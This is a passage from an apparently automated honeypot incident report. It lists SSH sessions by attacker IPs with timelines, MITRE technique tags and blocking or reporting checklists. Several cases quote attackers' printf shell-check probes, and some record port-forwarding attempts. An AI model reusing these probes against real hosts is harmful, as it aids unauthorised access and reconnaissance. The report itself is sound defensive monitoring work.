| `2026-12-05 00:09:56` | `cowrie.command.input` |
| `2026-12-05 00:09:56` | `cowrie.command.input` |
| `2026-12-05 00:09:56` | `cowrie.command.input` |
| `2026-12-05 00:09:56` | `cowrie.command.input` |
| `2026-12-05 00:09:56` | `cowrie.command.input` |
| `2026-12-05 00:09:56` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `195.178.110[.]217` to AbuseIPDB if not already reported
- [ ] Block `195.178.110[.]217` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-2e2e3da49e41

| Field | Detail |
|---|---|
| **Source IP** | `138.226.239[.]234` |
| **First Seen** | 2026-12-05 00:09 |
| **Last Seen** | 2026-12-05 00:09 |
| **Session Duration** | 4s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TCP Tunnel** | ⚠️ `cowrie.direct-tcpip` — port forwarding / proxy attempt |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-05 00:09:52` | `cowrie.session.connect` |
| `2026-12-05 00:09:53` | `cowrie.client.version` |
| `2026-12-05 00:09:53` | `cowrie.client.kex` |
| `2026-12-05 00:09:55` | `cowrie.login.success` |
| `2026-12-05 00:09:55` | `cowrie.direct-tcpip.request` |
| `2026-12-05 00:09:55` | `cowrie.direct-tcpip.data` |
| `2026-12-05 00:09:56` | `cowrie.direct-tcpip.request` |
| `2026-12-05 00:09:56` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `138.226.239[.]234` to AbuseIPDB if not already reported
- [ ] Block `138.226.239[.]234` at perimeter firewall / security group
- [ ] Investigate TCP tunnel target — port forwarding via honeypot
- [ ] Confirm tunnel target is not internal infrastructure
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-7fbeed241735

| Field | Detail |
|---|---|
| **Source IP** | `195.178.110[.]217` |
| **First Seen** | 2026-12-05 00:11 |
| **Last Seen** | 2026-12-05 00:11 |
| **Session Duration** | 6s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_f47b8bbd8ba8594692a396efba2ccd28_small_control'"'"' '"'"'check_f47b8bbd8ba8594692a396efba2ccd28'"'"'', printf '\n%s|%s\n' 'check_f47b8bbd8ba8594692a396efba2ccd28_small_control' 'check_f47b8bbd8ba8594692a396efba2ccd28', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_f47b8bbd8ba8594692a396efba2ccd28_small_math'"'"' "$((774*98+23))"', (774*98+23, printf '\n%s|%s\n' 'check_f47b8bbd8ba8594692a396efba2ccd28_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-05 00:11:09` | `cowrie.session.connect` |
| `2026-12-05 00:11:10` | `cowrie.client.version` |
| `2026-12-05 00:11:10` | `cowrie.client.kex` |
| `2026-12-05 00:11:11` | `cowrie.login.success` |
| `2026-12-05 00:11:13` | `cowrie.client.size` |
| `2026-12-05 00:11:14` | `cowrie.session.params` |
| `2026-12-05 00:11:14` | `cowrie.command.input` |
| `2026-12-05 00:11:14` | `cowrie.command.input` |
| `2026-12-05 00:11:14` | `cowrie.command.input` |
| `2026-12-05 00:11:14` | `cowrie.command.input` |
| `2026-12-05 00:11:14` | `cowrie.command.input` |
| `2026-12-05 00:11:14` | `cowrie.command.input` |
| `2026-12-05 00:11:14` | `cowrie.command.input` |
| `2026-12-05 00:11:14` | `cowrie.command.input` |
| `2026-12-05 00:11:14` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `195.178.110[.]217` to AbuseIPDB if not already reported
- [ ] Block `195.178.110[.]217` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-95ab956530e0

| Field | Detail |
|---|---|
| **Source IP** | `195.178.110[.]217` |
| **First Seen** | 2026-12-05 00:12 |
| **Last Seen** | 2026-12-05 00:12 |
| **Session Duration** | 6s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_8c202bdcf0e2e1f08a1f34fc04ffd1ef_small_control'"'"' '"'"'check_8c202bdcf0e2e1f08a1f34fc04ffd1ef'"'"'', printf '\n%s|%s\n' 'check_8c202bdcf0e2e1f08a1f34fc04ffd1ef_small_control' 'check_8c202bdcf0e2e1f08a1f34fc04ffd1ef', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_8c202bdcf0e2e1f08a1f34fc04ffd1ef_small_math'"'"' "$((978*328+80))"', (978*328+80, printf '\n%s|%s\n' 'check_8c202bdcf0e2e1f08a1f34fc04ffd1ef_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-05 00:12:27` | `cowrie.session.connect` |
| `2026-12-05 00:12:27` | `cowrie.client.version` |
| `2026-12-05 00:12:27` | `cowrie.client.kex` |
| `2026-12-05 00:12:28` | `cowrie.login.success` |
| `2026-12-05 00:12:30` | `cowrie.client.size` |
| `2026-12-05 00:12:31` | `cowrie.session.params` |
| `2026-12-05 00:12:31` | `cowrie.command.input` |
| `2026-12-05 00:12:31` | `cowrie.command.input` |
| `2026-12-05 00:12:31` | `cowrie.command.input` |
| `2026-12-05 00:12:31` | `cowrie.command.input` |
| `2026-12-05 00:12:31` | `cowrie.command.input` |
| `2026-12-05 00:12:31` | `cowrie.command.input` |
| `2026-12-05 00:12:31` | `cowrie.command.input` |
| `2026-12-05 00:12:31` | `cowrie.command.input` |
| `2026-12-05 00:12:31` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `195.178.110[.]217` to AbuseIPDB if not already reported
- [ ] Block `195.178.110[.]217` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-a791d6f4d65a

| Field | Detail |
|---|---|
| **Source IP** | `80.94.95[.]116` |
| **First Seen** | 2026-12-05 00:12 |
| **Last Seen** | 2026-12-05 00:12 |
| **Session Duration** | 3s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TCP Tunnel** | ⚠️ `cowrie.direct-tcpip` — port forwarding / proxy attempt |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-05 00:12:53` | `cowrie.session.connect` |
| `2026-12-05 00:12:54` | `cowrie.client.version` |
| `2026-12-05 00:12:55` | `cowrie.client.kex` |
| `2026-12-05 00:12:56` | `cowrie.login.success` |
| `2026-12-05 00:12:56` | `cowrie.direct-tcpip.request` |
| `2026-12-05 00:12:56` | `cowrie.direct-tcpip.data` |
| `2026-12-05 00:12:56` | `cowrie.direct-tcpip.request` |
| `2026-12-05 00:12:57` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `80.94.95[.]116` to AbuseIPDB if not already reported
- [ ] Block `80.94.95[.]116` at perimeter firewall / security group
- [ ] Investigate TCP tunnel target — port forwarding via honeypot
- [ ] Confirm tunnel target is not internal infrastructure
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-e28bc138b143

| Field | Detail |
|---|---|
| **Source IP** | `195.178.110[.]217` |
| **First Seen** | 2026-12-05 00:13 |
| **Last Seen** | 2026-12-05 00:13 |
| **Session Duration** | 7s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_f6da6e9a989488e82358d9e962fc1846_small_control'"'"' '"'"'check_f6da6e9a989488e82358d9e962fc1846'"'"'', printf '\n%s|%s\n' 'check_f6da6e9a989488e82358d9e962fc1846_small_control' 'check_f6da6e9a989488e82358d9e962fc1846', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_f6da6e9a989488e82358d9e962fc1846_small_math'"'"' "$((384*567+48))"', (384*567+48, printf '\n%s|%s\n' 'check_f6da6e9a989488e82358d9e962fc1846_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-05 00:13:44` | `cowrie.session.connect` |
| `2026-12-05 00:13:45` | `cowrie.client.version` |
| `2026-12-05 00:13:45` | `cowrie.client.kex` |
| `2026-12-05 00:13:47` | `cowrie.login.success` |
| `2026-12-05 00:13:48` | `cowrie.client.size` |
| `2026-12-05 00:13:49` | `cowrie.session.params` |
| `2026-12-05 00:13:50` | `cowrie.command.input` |
| `2026-12-05 00:13:50` | `cowrie.command.input` |
| `2026-12-05 00:13:50` | `cowrie.command.input` |
| `2026-12-05 00:13:50` | `cowrie.command.input` |
| `2026-12-05 00:13:50` | `cowrie.command.input` |
| `2026-12-05 00:13:50` | `cowrie.command.input` |
| `2026-12-05 00:13:50` | `cowrie.command.input` |
| `2026-12-05 00:13:50` | `cowrie.command.input` |
| `2026-12-05 00:13:50` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `195.178.110[.]217` to AbuseIPDB if not already reported
- [ ] Block `195.178.110[.]217` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-e792a2a1e0ce

| Field | Detail |
|---|---|
| **Source IP** | `195.178.110[.]217` |
| **First Seen** | 2026-12-05 00:15 |
| **Last Seen** | 2026-12-05 00:15 |
| **Session Duration** | 6s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_9abe508680529b5c679d1cafdbc4c972_small_control'"'"' '"'"'check_9abe508680529b5c679d1cafdbc4c972'"'"'', printf '\n%s|%s\n' 'check_9abe508680529b5c679d1cafdbc4c972_small_control' 'check_9abe508680529b5c679d1cafdbc4c972', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_9abe508680529b5c679d1cafdbc4c972_small_math'"'"' "$((732*795+39))"', (732*795+39, printf '\n%s|%s\n' 'check_9abe508680529b5c679d1cafdbc4c972_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-05 00:15:02` | `cowrie.session.connect` |
| `2026-12-05 00:15:03` | `cowrie.client.version` |
| `2026-12-05 00:15:03` | `cowrie.client.kex` |
| `2026-12-05 00:15:04` | `cowrie.login.success` |
| `2026-12-05 00:15:06` | `cowrie.client.size` |
| `2026-12-05 00:15:06` | `cowrie.session.params` |
| `2026-12-05 00:15:07` | `cowrie.command.input` |
| `2026-12-05 00:15:07` | `cowrie.command.input` |
| `2026-12-05 00:15:07` | `cowrie.command.input` |
| `2026-12-05 00:15:07` | `cowrie.command.input` |
| `2026-12-05 00:15:07` | `cowrie.command.input` |
| `2026-12-05 00:15:07` | `cowrie.command.input` |
| `2026-12-05 00:15:07` | `cowrie.command.input` |
| `2026-12-05 00:15:07` | `cowrie.command.input` |
| `2026-12-05 00:15:07` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `195.178.110[.]217` to AbuseIPDB if not already reported
- [ ] Block `195.178.110[.]217` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-244057f4a64f

| Field | Detail |
|---|---|
| **Source IP** | `195.178.110[.]217` |
| **First Seen** | 2026-12-05 00:16 |
| **Last Seen** | 2026-12-05 00:16 |
| **Session Duration** | 6s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_07736241447d787fc27eebd5ce32cdc9_small_control'"'"' '"'"'check_07736241447d787fc27eebd5ce32cdc9'"'"'', printf '\n%s|%s\n' 'check_07736241447d787fc27eebd5ce32cdc9_small_control' 'check_07736241447d787fc27eebd5ce32cdc9', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_07736241447d787fc27eebd5ce32cdc9_small_math'"'"' "$((911*379+65))"', (911*379+65, printf '\n%s|%s\n' 'check_07736241447d787fc27eebd5ce32cdc9_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-05 00:16:20` | `cowrie.session.connect` |
| `2026-12-05 00:16:21` | `cowrie.client.version` |
| `2026-12-05 00:16:21` | `cowrie.client.kex` |
| `2026-12-05 00:16:22` | `cowrie.login.success` |
| `2026-12-05 00:16:23` | `cowrie.client.size` |
| `2026-12-05 00:16:24` | `cowrie.session.params` |
| `2026-12-05 00:16:25` | `cowrie.command.input` |
| `2026-12-05 00:16:25` | `cowrie.command.input` |
| `2026-12-05 00:16:25` | `cowrie.command.input` |
| `2026-12-05 00:16:25` | `cowrie.command.input` |
| `2026-12-05 00:16:25` | `cowrie.command.input` |
| `2026-12-05 00:16:25` | `cowrie.command.input` |
| `2026-12-05 00:16:25` | `cowrie.command.input` |
| `2026-12-05 00:16:25` | `cowrie.command.input` |
| `2026-12-05 00:16:25` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `195.178.110[.]217` to AbuseIPDB if not already reported
- [ ] Block `195.178.110[.]217` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-0f5590429c67

| Field | Detail |
|---|---|
| **Source IP** | `195.178.110[.]217` |
| **First Seen** | 2026-12-05 00:17 |
| **Last Seen** | 2026-12-05 00:17 |
| **Session Duration** | 5s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_8e33972b2438beec69ea1274678284e7_small_control'"'"' '"'"'check_8e33972b2438beec69ea1274678284e7'"'"'', printf '\n%s|%s\n' 'check_8e33972b2438beec69ea1274678284e7_small_control' 'check_8e33972b2438beec69ea1274678284e7', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_8e33972b2438beec69ea1274678284e7_small_math'"'"' "$((512*51+29))"', (512*51+29, printf '\n%s|%s\n' 'check_8e33972b2438beec69ea1274678284e7_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-05 00:17:40` | `cowrie.session.connect` |
| `2026-12-05 00:17:40` | `cowrie.client.version` |
| `2026-12-05 00:17:40` | `cowrie.client.kex` |
| `2026-12-05 00:17:42` | `cowrie.login.success` |
| `2026-12-05 00:17:42` | `cowrie.client.size` |
| `2026-12-05 00:17:43` | `cowrie.session.params` |
| `2026-12-05 00:17:43` | `cowrie.command.input` |
| `2026-12-05 00:17:43` | `cowrie.command.input` |
| `2026-12-05 00:17:43` | `cowrie.command.input` |
| `2026-12-05 00:17:43` | `cowrie.command.input` |
| `2026-12-05 00:17:43` | `cowrie.command.input` |
| `2026-12-05 00:17:43` | `cowrie.command.input` |
| `2026-12-05 00:17:43` | `cowrie.command.input` |
| `2026-12-05 00:17:43` | `cowrie.command.input` |
| `2026-12-05 00:17:43` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `195.178.110[.]217` to AbuseIPDB if not already reported
- [ ] Block `195.178.110[.]217` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-ea2e66c13bea

| Field | Detail |
|---|---|
| **Source IP** | `195.178.110[.]217` |
| **First Seen** | 2026-12-05 00:18 |
| **Last Seen** | 2026-12-05 00:19 |
| **Session Duration** | 5s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_b3d04b9d58cb7b4b088c45a2298710a1_small_control'"'"' '"'"'check_b3d04b9d58cb7b4b088c45a2298710a1'"'"'', printf '\n%s|%s\n' 'check_b3d04b9d58cb7b4b088c45a2298710a1_small_control' 'check_b3d04b9d58cb7b4b088c45a2298710a1', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_b3d04b9d58cb7b4b088c45a2298710a1_small_math'"'"' "$((171*529+55))"', (171*529+55, printf '\n%s|%s\n' 'check_b3d04b9d58cb7b4b088c45a2298710a1_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-05 00:18:55` | `cowrie.session.connect` |
| `2026-12-05 00:18:55` | `cowrie.client.version` |
| `2026-12-05 00:18:55` | `cowrie.client.kex` |
| `2026-12-05 00:18:56` | `cowrie.login.success` |
| `2026-12-05 00:18:58` | `cowrie.client.size` |
| `2026-12-05 00:18:58` | `cowrie.session.params` |
| `2026-12-05 00:18:59` | `cowrie.command.input` |
| `2026-12-05 00:18:59` | `cowrie.command.input` |
| `2026-12-05 00:18:59` | `cowrie.command.input` |
| `2026-12-05 00:18:59` | `cowrie.command.input` |
| `2026-12-05 00:18:59` | `cowrie.command.input` |
| `2026-12-05 00:18:59` | `cowrie.command.input` |
| `2026-12-05 00:18:59` | `cowrie.command.input` |
| `2026-12-05 00:18:59` | `cowrie.command.input` |
| `2026-12-05 00:18:59` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `195.178.110[.]217` to AbuseIPDB if not already reported
- [ ] Block `195.178.110[.]217` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-e10a0ea08ba6

| Field | Detail |
|---|---|
| **Source IP** | `195.178.110[.]217` |
| **First Seen** | 2026-12-05 00:20 |
| **Last Seen** | 2026-12-05 00:20 |
| **Session Duration** | 5s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_ecf457d9ba35c670c94eacd511d3674e_small_control'"'"' '"'"'check_ecf457d9ba35c670c94eacd511d3674e'"'"'', printf '\n%s|%s\n' 'check_ecf457d9ba35c670c94eacd511d3674e_small_control' 'check_ecf457d9ba35c670c94eacd511d3674e', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_ecf457d9ba35c670c94eacd511d3674e_small_math'"'"' "$((841*688+36))"', (841*688+36, printf '\n%s|%s\n' 'check_ecf457d9ba35c670c94eacd511d3674e_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-05 00:20:10` | `cowrie.session.connect` |
| `2026-12-05 00:20:11` | `cowrie.client.version` |
| `2026-12-05 00:20:11` | `cowrie.client.kex` |
| `2026-12-05 00:20:12` | `cowrie.login.success` |
| `2026-12-05 00:20:13` | `cowrie.client.size` |
| `2026-12-05 00:20:13` | `cowrie.session.params` |
| `2026-12-05 00:20:14` | `cowrie.command.input` |
| `2026-12-05 00:20:14` | `cowrie.command.input` |
| `2026-12-05 00:20:14` | `cowrie.command.input` |
| `2026-12-05 00:20:14` | `cowrie.command.input` |
| `2026-12-05 00:20:14` | `cowrie.command.input` |
| `2026-12-05 00:20:14` | `cowrie.command.input` |
| `2026-12-05 00:20:14` | `cowrie.command.input` |
| `2026-12-05 00:20:14` | `cowrie.command.input` |
| `2026-12-05 00:20:14` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `195.178.110[.]217` to AbuseIPDB if not already reported
- [ ] Block `195.178.110[.]217` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-ba55da04f54a

| Field | Detail |
|---|---|
| **Source IP** | `138.226.239[.]233` |
| **First Seen** | 2026-12-05 00:20 |
| **Last Seen** | 2026-12-05 00:20 |
| **Session Duration** | 2s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TCP Tunnel** | ⚠️ `cowrie.direct-tcpip` — port forwarding / proxy attempt |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-05 00:20:27` | `cowrie.session.connect` |
| `2026-12-05 00:20:27` | `cowrie.client.version` |
| `2026-12-05 00:20:27` | `cowrie.client.kex` |
| `2026-12-05 00:20:28` | `cowrie.login.success` |
| `2026-12-05 00:20:29` | `cowrie.direct-tcpip.request` |
| `2026-12-05 00:20:29` | `cowrie.direct-tcpip.data` |
| `2026-12-05 00:20:29` | `cowrie.direct-tcpip.request` |
| `2026-12-05 00:20:29` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `138.226.239[.]233` to AbuseIPDB if not already reported
- [ ] Block `138.226.239[.]233` at perimeter firewall / security group
- [ ] Investigate TCP tunnel target — port forwarding via honeypot
- [ ] Confirm tunnel target is not internal infrastructure
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-22a4c60e9eac

| Field | Detail |
|---|---|
| **Source IP** | `195.178.110[.]217` |
| **First Seen** | 2026-12-05 00:21 |
| **Last Seen** | 2026-12-05 00:21 |
| **Session Duration** | 6s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_75f4662ae186f231a13b2d90c457649a_small_control'"'"' '"'"'check_75f4662ae186f231a13b2d90c457649a'"'"'', printf '\n%s|%s\n' 'check_75f4662ae186f231a13b2d90c457649a_small_control' 'check_75f4662ae186f231a13b2d90c457649a', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_75f4662ae186f231a13b2d90c457649a_small_math'"'"' "$((287*389+30))"', (287*389+30, printf '\n%s|%s\n' 'check_75f4662ae186f231a13b2d90c457649a_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-05 00:21:26` | `cowrie.session.connect` |
| `2026-12-05 00:21:27` | `cowrie.client.version` |
| `2026-12-05 00:21:27` | `cowrie.client.kex` |
| `2026-12-05 00:21:28` | `cowrie.login.success` |
| `2026-12-05 00:21:29` | `cowrie.client.size` |
| `2026-12-05 00:21:30` | `cowrie.session.params` |
| `2026-12-05 00:21:31` | `cowrie.command.input` |
| `2026-12-05 00:21:31` | `cowrie.command.input` |
| `2026-12-05 00:21:31` | `cowrie.command.input` |
| `2026-12-05 00:21:31` | `cowrie.command.input` |
| `2026-12-05 00:21:31` | `cowrie.command.input` |
| `2026-12-05 00:21:31` | `cowrie.command.input` |
| `2026-12-05 00:21:31` | `cowrie.command.input` |
| `2026-12-05 00:21:31` | `cowrie.command.input` |
| `2026-12-05 00:21:31` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `195.178.110[.]217` to AbuseIPDB if not already reported
- [ ] Block `195.178.110[.]217` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### Additional priority cases (86) — compact view

| Case | Severity | Source IP | First Seen | Auth | Cmds | DL | TTPs |
|---|---|---|---|---|---|---|---|
| IR-97a296c5e24a | HIGH | `195.178.110[.]217` | 2026-12-05 00:22 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-af8d3078808a | HIGH | `49.37.214[.]53` | 2026-12-05 00:23 | Y | 2 | 1 | `T1021.004 · T1078 · T1105` |
| IR-dceae1b70dba | HIGH | `195.178.110[.]217` | 2026-12-05 00:23 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-4ccdcce9cb58 | HIGH | `49.37.214[.]53` | 2026-12-05 00:24 | Y | 0 | 0 | `T1078 · T1592` |
| IR-f44deb96059f | HIGH | `195.178.110[.]217` | 2026-12-05 00:25 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-59811b35c8ac | HIGH | `195.178.110[.]217` | 2026-12-05 00:26 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-e1dc479878c5 | HIGH | `195.178.110[.]217` | 2026-12-05 00:27 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-65516acf6200 | HIGH | `195.178.110[.]217` | 2026-12-05 00:29 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-6df8ed5a996a | HIGH | `195.178.110[.]217` | 2026-12-05 00:30 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-a4cfb0a79fa2 | HIGH | `195.178.110[.]217` | 2026-12-05 00:31 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-23b7ea6f580f | HIGH | `195.178.110[.]217` | 2026-12-05 00:33 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-b40cc3c4dad5 | HIGH | `195.178.110[.]217` | 2026-12-05 00:34 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-af4452e46e68 | HIGH | `195.178.110[.]217` | 2026-12-05 00:35 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-63dae42961e0 | HIGH | `31.59.120[.]158` | 2026-12-05 00:35 | Y | 1 | 0 | `T1078 · T1592` |
| IR-a817a54e31dc | HIGH | `195.178.110[.]217` | 2026-12-05 00:36 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-bb9a71b0d824 | HIGH | `195.178.110[.]217` | 2026-12-05 00:38 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-dcc7439ba436 | HIGH | `78.128.112[.]74` | 2026-12-05 00:38 | Y | 1 | 0 | `T1078 · T1592` |
| IR-3d6ee507e1d0 | HIGH | `195.178.110[.]217` | 2026-12-05 00:39 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-dbd362b67e9a | HIGH | `195.178.110[.]217` | 2026-12-05 00:40 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-ab596bc23e0c | HIGH | `195.178.110[.]217` | 2026-12-05 00:41 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-b955f768c2f3 | HIGH | `195.178.110[.]217` | 2026-12-05 00:43 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-74c6319f916e | HIGH | `195.178.110[.]217` | 2026-12-05 00:44 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-90b3b232e6bb | HIGH | `195.178.110[.]217` | 2026-12-05 00:45 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-3b9e2a9686b5 | HIGH | `195.178.110[.]217` | 2026-12-05 00:47 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-b6dd57c4862d | HIGH | `195.178.110[.]217` | 2026-12-05 00:48 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-acf42b50f5b0 | HIGH | `195.178.110[.]217` | 2026-12-05 00:49 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-8f3edb36ce4f | HIGH | `195.178.110[.]217` | 2026-12-05 00:51 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-9838d569ad6f | HIGH | `195.178.110[.]217` | 2026-12-05 00:52 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-c267f9d70ee1 | HIGH | `195.178.110[.]217` | 2026-12-05 00:53 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-a9aa78bc2e36 | HIGH | `195.178.110[.]217` | 2026-12-05 00:54 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-7913cfc6250c | HIGH | `195.178.110[.]217` | 2026-12-05 00:56 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-b444626bd55b | HIGH | `195.178.110[.]217` | 2026-12-05 00:57 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-d35ff6cf9f34 | HIGH | `195.178.110[.]217` | 2026-12-05 00:58 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-c96ea88700a2 | HIGH | `195.178.110[.]217` | 2026-12-05 00:59 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-49bb84ba69b6 | HIGH | `193.47.62[.]152` | 2026-12-05 01:14 | Y | 1 | 0 | `T1078 · T1592` |
| IR-e8783fa5dd3e | HIGH | `209.99.190[.]186` | 2026-12-05 01:25 | Y | 1 | 0 | `T1078 · T1592` |
| IR-d770e68b78a8 | HIGH | `193.32.162[.]84` | 2026-12-05 01:31 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-b38d14c1d595 | HIGH | `121.227.31[.]13` | 2026-12-05 01:32 | Y | 2 | 1 | `T1021.004 · T1078 · T1105` |
